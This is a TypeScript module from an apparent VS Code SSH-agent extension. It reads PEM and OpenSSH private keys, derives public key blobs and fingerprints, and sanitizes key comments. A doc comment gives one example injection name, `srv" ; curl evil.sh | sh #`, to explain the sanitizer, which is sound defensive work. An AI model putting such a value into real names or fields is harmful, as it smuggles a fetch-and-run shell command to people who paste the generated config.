import { describeError } from './describeError';
import * as crypto from 'node:crypto';
import { encodeString, keyFingerprintOf } from './sshAgentProtocol';
import { notServedReason, readOpenSshPrivateKey } from './sshKeyOpenSsh';
import { rsaKeyRefusal } from './sshRsaBounds';

/**
 * Reading a stored private key into something that can sign, and deriving the public blob the
 * agent protocol advertises.
 *
 * <p><b>One road, two formats.</b> `readPrivateKey` is the only place key text becomes a key. A PEM
 * key (PKCS#8, PKCS#1, SEC1) goes to `crypto.createPrivateKey`. A key in the OpenSSH format — what
 * `ssh-keygen` writes by default, so the format most keys are in — goes to the reader in
 * `sshKeyOpenSsh.ts`, and that reader's answer is final: the library reads that format nowhere
 * (measured in the extension host, which is BoringSSL, and in plain Node), so a text the reader
 * refuses is never handed on to it.</p>
 *
 * <p><b>One check on every key the road yields</b> (#443). Whatever reader made the key, `readPrivateKey` holds an RSA key
 * to the bounds of `sshRsaBounds.ts` — length, exponent, primes, and numbers that belong together — read from the
 * key's own JWK, so the answer does not depend on the format. Before #443 a PEM key had none of them, and on Node a
 * PEM key whose exponents are 1 signed with the bare padded hash, which anyone can make.</p>
 *
 * <p>What neither gives is the SSH wire-format public key, which is what an agent must publish, so
 * that is derived here from the key's own numbers. For an OpenSSH-format key the derived blob must
 * be byte-equal to the public key in the file's header, or the key is refused: `ssh-keygen -lf` and
 * `ssh -i` read the header, and a file whose halves differ would show one fingerprint there and
 * another here. Only the derived blob is ever published.</p>
 *
 * <p><b>A key under its own passphrase is refused, with what to do.</b> OpenSSH encrypts its format
 * with bcrypt_pbkdf, which Node does not implement, and only a click could ask for a passphrase
 * while the agent also loads keys with no person there. The vault encrypts the key at rest and an
 * entry PIN adds a secret of its own, so the refusal says how to store a copy without the passphrase.</p>
 *
 * <p>Pure and `vscode`-free.</p>
 */

export type SshKeyAlgorithm = 'ssh-ed25519' | 'ssh-rsa' | 'ecdsa-sha2-nistp256' | 'ecdsa-sha2-nistp384' | 'ecdsa-sha2-nistp521';

export interface ParsedSshKey {
  key: crypto.KeyObject;
  algorithm: SshKeyAlgorithm;
  /** SSH wire format public key — what the agent advertises and a client matches against. */
  publicBlob: Buffer;
  /** `ssh-ed25519 AAAA… comment` — the authorized_keys line. The comment is sanitized. */
  publicLine: string;
  /**
   * `ssh-ed25519 AAAA…` with NO comment — the form that goes into a shell command.
   *
   * <p>Separate from `publicLine` on purpose: a comment is free text from an entity name, and
   * the Git signing config interpolates the key into a command a person pastes into a shell.
   * Base64 and a fixed algorithm name cannot carry a shell metacharacter; a comment can.</p>
   */
  publicKeyOnly: string;
  /** `SHA256:…`, as `ssh-keygen -lf` prints it. */
  fingerprint: string;
}

export type KeyParseResult =
  | { ok: true; key: ParsedSshKey }
  | { ok: false; reason: string };

const CURVE_NAMES: Record<string, SshKeyAlgorithm> = {
  prime256v1: 'ecdsa-sha2-nistp256',
  secp384r1: 'ecdsa-sha2-nistp384',
  secp521r1: 'ecdsa-sha2-nistp521',
};

const CURVE_IDENTIFIERS: Record<SshKeyAlgorithm, string> = {
  'ecdsa-sha2-nistp256': 'nistp256',
  'ecdsa-sha2-nistp384': 'nistp384',
  'ecdsa-sha2-nistp521': 'nistp521',
  'ssh-ed25519': '',
  'ssh-rsa': '',
};

/** An SSH mpint: two's-complement, so a leading high bit gets a zero byte in front. */
function encodeMpint(value: Buffer): Buffer {
  let start = 0;
  while (start < value.length - 1 && value[start] === 0) {
    start += 1;
  }
  const trimmed = value.subarray(start);
  return encodeString(trimmed[0] & 0x80 ? Buffer.concat([Buffer.from([0]), trimmed]) : trimmed);
}

interface PublicJwk {
  n?: string;
  e?: string;
  x?: string;
  y?: string;
}

function jwkBytes(value: string | undefined): Buffer {
  return Buffer.from(value ?? '', 'base64url');
}

/** An EC public blob: the curve name and the uncompressed point `0x04 || X || Y`. */
function ecPublicBlob(algorithm: SshKeyAlgorithm, jwk: PublicJwk): Buffer | undefined {
  const x = jwkBytes(jwk.x);
  const y = jwkBytes(jwk.y);
  if (x.length === 0 || y.length === 0) {
    return undefined;
  }
  const point = Buffer.concat([Buffer.from([0x04]), x, y]);
  return Buffer.concat([
    encodeString(algorithm),
    encodeString(CURVE_IDENTIFIERS[algorithm]),
    encodeString(point),
  ]);
}

function publicBlobFor(key: crypto.KeyObject, algorithm: SshKeyAlgorithm): Buffer | undefined {
  const jwk = crypto.createPublicKey(key).export({ format: 'jwk' }) as PublicJwk;
  if (algorithm === 'ssh-ed25519') {
    return Buffer.concat([encodeString(algorithm), encodeString(jwkBytes(jwk.x))]);
  }
  if (algorithm === 'ssh-rsa') {
    // The SSH order is exponent then modulus, which is the reverse of how they are usually read.
    return Buffer.concat([encodeString(algorithm), encodeMpint(jwkBytes(jwk.e)), encodeMpint(jwkBytes(jwk.n))]);
  }
  return ecPublicBlob(algorithm, jwk);
}

const SIMPLE_ALGORITHMS: Record<string, SshKeyAlgorithm> = {
  ed25519: 'ssh-ed25519',
  rsa: 'ssh-rsa',
};

function curveAlgorithm(key: crypto.KeyObject): SshKeyAlgorithm | undefined {
  const curve = key.asymmetricKeyDetails?.namedCurve;
  return curve === undefined ? undefined : CURVE_NAMES[curve];
}

function algorithmOf(key: crypto.KeyObject): SshKeyAlgorithm | undefined {
  const type = key.asymmetricKeyType ?? '';
  if (type === 'ec') {
    return curveAlgorithm(key);
  }
  return SIMPLE_ALGORITHMS[type];
}

// The fingerprint reads a public blob, which is protocol, so it lives in `sshAgentProtocol.ts`
// (the userauth parser needs it for a host key, and this file already imports that one). It is
// re-exported so `hostKeyPin.ts` and the tests keep their import.
export { keyFingerprintOf };

/** What names the OpenSSH format in a key text. A text that holds it is the reader's, whatever else it holds. */
const OPENSSH_FORMAT_MARK = 'OPENSSH PRIVATE KEY';

const HEADER_MISMATCH_REASON =
  'the public key in the file does not belong to the private key in it. Do not use this file — ' +
  'export the key again where it was made';

/** The key, with the public blob of the file's header when the format has one, or the reason it was not read. */
type PrivateKeyRead = { ok: true; key: crypto.KeyObject; headerBlob?: Buffer } | { ok: false; reason: string };

/** The key a reader makes of the text: the OpenSSH format's own reader, or the library for PEM. Only `readPrivateKey` calls it. */
function keyOfText(text: string): PrivateKeyRead {
  // Decided BEFORE `createPrivateKey`, which answers this format with `NO_START_LINE`. The reader's
  // answer is final: a refused OpenSSH text is not offered to the library as something else.
  if (text.includes(OPENSSH_FORMAT_MARK)) {
    return readOpenSshPrivateKey(text);
  }
  try {
    return { ok: true, key: crypto.createPrivateKey(text) };
  } catch (error) {
    return { ok: false, reason: `the key could not be read: ${describeError(error)}` };
  }
}

/** The one road from key text to a key: every key, whichever reader made it, is held to the RSA bounds before anything signs with it. */
function readPrivateKey(text: string): PrivateKeyRead {
  const read = keyOfText(text);
  const refusal = read.ok ? rsaKeyRefusal(read.key) : undefined;
  return refusal === undefined ? read : { ok: false, reason: refusal };
}

/** The header's public key must be, byte for byte, the blob derived from the private key — the one the agent publishes. */
function agreeingWithHeader(described: KeyParseResult, headerBlob: Buffer | undefined): KeyParseResult {
  if (!described.ok || headerBlob === undefined || headerBlob.equals(described.key.publicBlob)) {
    return described;
  }
  return { ok: false, reason: HEADER_MISMATCH_REASON };
}

/** Read a stored private key. The result carries the reason on failure — it reaches the user. */
export function parseSshPrivateKey(content: string, comment = ''): KeyParseResult {
  const text = content.trim();
  if (text.length === 0) {
    return { ok: false, reason: 'the stored key is empty' };
  }
  const read = readPrivateKey(text);
  return read.ok ? agreeingWithHeader(describeKey(read.key, comment), read.headerBlob) : read;
}

function unsupportedReason(key: crypto.KeyObject): string {
  return notServedReason(key.asymmetricKeyType ?? 'that');
}

/** Everything the agent publishes about a key it can serve, or why it cannot serve this one. */
function describeKey(key: crypto.KeyObject, comment: string): KeyParseResult {
  const algorithm = algorithmOf(key);
  if (algorithm === undefined) {
    return { ok: false, reason: unsupportedReason(key) };
  }
  const publicBlob = publicBlobFor(key, algorithm);
  if (publicBlob === undefined) {
    return { ok: false, reason: 'the public half of the key could not be derived' };
  }
  return { ok: true, key: publishedKey(key, algorithm, publicBlob, comment) };
}

/**
 * An SSH key comment, reduced to what a comment is allowed to be.
 *
 * <p><b>This is a security boundary, not tidiness.</b> The comment is an ENTITY NAME, and an
 * entity name can arrive from a CSV or JSON export somebody else wrote (`importFormats.ts`) or
 * from a shared item. `publicLine` ends up inside a `git config … "key::…"` line that
 * *Copy Git Signing Config* puts on the clipboard for a person to paste into a shell — so a name
 * like `srv" ; curl evil.sh | sh #` would run when they did exactly what the feature told them
 * to. Names are also written into `authorized_keys`, where a newline would forge a second entry.</p>
 *
 * <p>So: letters, digits, and the punctuation real key comments contain (`@ . _ - +`), spaces
 * collapsed, length capped. Everything else is dropped rather than escaped — escaping is
 * shell-specific and there is no shell here to be specific about.</p>
 */
export function sanitizeKeyComment(comment: string): string {
  return comment
    .replace(/[^A-Za-z0-9@._+-]+/g, ' ')
    .replace(/\s+/g, ' ')
    .trim()
    .slice(0, 64);
}

function publishedKey(
  key: crypto.KeyObject,
  algorithm: SshKeyAlgorithm,
  publicBlob: Buffer,
  comment: string,
): ParsedSshKey {
  const safe = sanitizeKeyComment(comment);
  const suffix = safe.length > 0 ? ` ${safe}` : '';
  return {
    key,
    algorithm,
    publicBlob,
    publicLine: `${algorithm} ${publicBlob.toString('base64')}${suffix}`,
    // The key WITHOUT its comment: what `user.signingkey` needs, and the only form that goes
    // near a shell command. Git does not want the comment, so it is not given the chance.
    publicKeyOnly: `${algorithm} ${publicBlob.toString('base64')}`,
    fingerprint: keyFingerprintOf(publicBlob),
  };
}
